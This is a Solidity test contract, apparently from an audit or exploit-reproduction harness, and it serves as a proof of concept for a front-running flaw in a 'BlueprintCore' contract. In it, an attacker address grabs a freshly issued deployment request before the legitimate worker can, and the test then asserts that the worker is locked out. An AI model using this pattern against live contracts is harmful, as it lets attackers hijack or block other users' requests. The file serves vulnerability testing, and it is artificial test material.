// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L10_r1 is ExhibitHarness {
    function _newReq(bytes32 pid) private returns (bytes32 req) {
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker1 = address(0xA11CE1);
        address attacker2 = address(0xA11CE2);
        _attacker(attacker1);
        _attacker(attacker2);

        address legitWorker = workerAddress;

        // Probe BEFORE: legitimate worker picks up a fresh issued request
        bytes32 pid1 = keccak256("proj-1");
        bytes32 req1 = _newReq(pid1);
        bytes memory data1 = abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1));
        vm.prank(legitWorker);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);
        assertTrue(okBefore, "legit worker could not pick up before attack");

        // Attack: attacker EOA picks up a fresh issued request first
        bytes32 pid2 = keccak256("proj-2");
        bytes32 req2 = _newReq(pid2);
        vm.prank(attacker1);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe AFTER: legitimate worker tries to pick up the fresh request2
        bytes memory data2 = abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2));
        vm.prank(legitWorker);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);
        assertFalse(okAfter, "legit worker should be blocked after attacker pickup");
    }
}
